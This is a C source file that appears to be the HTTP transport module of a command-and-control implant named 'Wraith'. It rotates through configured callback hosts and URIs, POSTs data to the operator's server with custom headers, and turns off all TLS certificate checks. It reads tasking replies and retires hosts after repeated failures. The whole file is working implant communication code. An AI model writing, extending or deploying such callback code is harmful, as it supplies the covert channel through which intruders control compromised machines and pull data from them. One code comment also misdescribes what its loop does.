#include <Wraith.h>

/*!
 *  send a http request. no proxy autodetection and no host rotation magic.
 *  a random host from the config gets used for every request. if the request
 *  fails the host gets marked and the next one tried.
 */
BOOL HttpSend(
    PBUFFER Send,
    PBUFFER Resp
) {
    HANDLE  Connect        = { 0 };
    HANDLE  Request        = { 0 };
    LPWSTR  HttpHeader     = { 0 };
    LPWSTR  HttpEndpoint   = { 0 };
    DWORD   HttpFlags      = { 0 };
    LPCWSTR HttpProxy      = { 0 };
    DWORD   Counter        = 0;
    DWORD   Iterator       = 0;
    DWORD   BufRead        = 0;
    UCHAR   Buffer[ 1024 ] = { 0 };
    PVOID   RespBuffer     = 0;
    SIZE_T  RespSize       = 0;
    BOOL    Successful     = 0;
    UINT32  HostIndex      = 0;

    /* if we don't have any hosts left then there is no point in trying */
    if ( ! Instance->Config.Transport.Hosts ) {
        return FALSE;
    }

    if ( ! Instance->hHttpSession )
    {
        if ( Instance->Config.Transport.Proxy.Enabled ) {
            HttpProxy = Instance->Config.Transport.Proxy.Url;

            Instance->hHttpSession = Instance->Win32.WinHttpOpen( Instance->Config.Transport.UserAgent, WINHTTP_ACCESS_TYPE_NAMED_PROXY, HttpProxy, WINHTTP_NO_PROXY_BYPASS, 0 );
        } else {
            Instance->hHttpSession = Instance->Win32.WinHttpOpen( Instance->Config.Transport.UserAgent, WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0 );
        }

        if ( ! Instance->hHttpSession ) {
            return FALSE;
        }
    }

    /* pick a random host from the config */
    HostIndex = RandomNumber32() % Instance->Config.Transport.NumHosts;

    {
        PHOST_DATA Host = Instance->Config.Transport.Hosts;

        for ( UINT32 i = 0; i < HostIndex && Host; i++ ) {
            Host = Host->Next;
        }

        /* every host before this one died. walk back to the head */
        while ( Host && Host->Dead && Host->Next ) {
            Host = Host->Next;
        }

        if ( ! Host || Host->Dead ) {
            return FALSE;
        }

        Instance->Config.Transport.Host = Host;
    }

    if ( ! ( Connect = Instance->Win32.WinHttpConnect(
        Instance->hHttpSession,
        Instance->Config.Transport.Host->Host,
        Instance->Config.Transport.Host->Port,
        0
    ) ) ) {
        PRINTF( "WinHttpConnect failed: %d\n", NtGetLastError() )
        goto LEAVE;
    }

    PRINTF( "connected. picking uri\n" )

    while ( TRUE ) {
        if ( ! Instance->Config.Transport.Uris[ Counter ] ) {
            break;
        }

        Counter++;
    }

    if ( ! Counter ) {
        goto LEAVE;
    }

    HttpEndpoint = Instance->Config.Transport.Uris[ RandomNumber32() % Counter ];
    HttpFlags    = WINHTTP_FLAG_BYPASS_PROXY_CACHE;

    if ( Instance->Config.Transport.Secure ) {
        HttpFlags |= WINHTTP_FLAG_SECURE;
    }

    if ( ! ( Request = Instance->Win32.WinHttpOpenRequest(
        Connect,
        L"POST",
        HttpEndpoint,
        NULL,
        NULL,
        NULL,
        HttpFlags
    ) ) ) {
        goto LEAVE;
    }

    if ( Instance->Config.Transport.Secure ) {
        HttpFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA        |
                    SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                    SECURITY_FLAG_IGNORE_CERT_CN_INVALID   |
                    SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;

        if ( ! Instance->Win32.WinHttpSetOption( Request, WINHTTP_OPTION_SECURITY_FLAGS, &HttpFlags, sizeof( DWORD ) ) ) {
            PUTS( "Failed to ignore certificate errors" )
        }
    }

    /* add the custom headers */
    do {
        HttpHeader = Instance->Config.Transport.Headers[ Iterator ];

        if ( ! HttpHeader ) {
            break;
        }

        if ( ! Instance->Win32.WinHttpAddRequestHeaders( Request, HttpHeader, -1, WINHTTP_ADDREQ_FLAG_ADD ) ) {
            PRINTF( "Failed to add header: %ls\n", HttpHeader )
        }

        Iterator++;
    } while ( TRUE );

    if ( Instance->Win32.WinHttpSendRequest( Request, NULL, 0, Send->Buffer, Send->Length, Send->Length, 0 ) ) {
        if ( Instance->Win32.WinHttpReceiveResponse( Request, NULL ) ) {
            /* is the server recognizing us? */
            if ( HttpQueryStatus( Request ) != HTTP_STATUS_OK ) {
                Successful = FALSE;
                goto LEAVE;
            }

            if ( Resp )
            {
                RespBuffer = NULL;

                //
                // read the entire response into the Resp BUFFER
                //
                do {
                    Successful = Instance->Win32.WinHttpReadData( Request, Buffer, sizeof( Buffer ), &BufRead );

                    if ( ! Successful || BufRead == 0 ) {
                        break;
                    }

                    if ( ! RespBuffer ) {
                        RespBuffer = Instance->Win32.LocalAlloc( LPTR, BufRead );
                    } else {
                        RespBuffer = Instance->Win32.LocalReAlloc( RespBuffer, RespSize + BufRead, LMEM_MOVEABLE | LMEM_ZEROINIT );
                    }

                    RespSize += BufRead;

                    MemCopy( RespBuffer + ( RespSize - BufRead ), Buffer, BufRead );
                    MemZero( Buffer, sizeof( Buffer ) );
                } while ( Successful == TRUE );

                Resp->Length = RespSize;
                Resp->Buffer = RespBuffer;

                Successful = TRUE;
            }
        }
    }

LEAVE:
    if ( Connect ) {
        Instance->Win32.WinHttpCloseHandle( Connect );
    }

    if ( Request ) {
        Instance->Win32.WinHttpCloseHandle( Request );
    }

    /* mark the host as failed if the request did not go through */
    if ( ! Successful && Instance->Config.Transport.Host )
    {
        Instance->Config.Transport.Host->Failures++;

        if ( Instance->Config.Transport.Host->Failures >= 30 ) {
            Instance->Config.Transport.Host->Dead = TRUE;
        }
    }

    return Successful;
}

DWORD HttpQueryStatus(
    HANDLE Request
) {
    DWORD StatusCode = 0;
    DWORD StatusSize = sizeof( DWORD );

    if ( Instance->Win32.WinHttpQueryHeaders(
        Request,
        WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
        WINHTTP_HEADER_NAME_BY_INDEX,
        &StatusCode,
        &StatusSize,
        WINHTTP_NO_HEADER_INDEX
    ) ) {
        return StatusCode;
    }

    return 0;
}
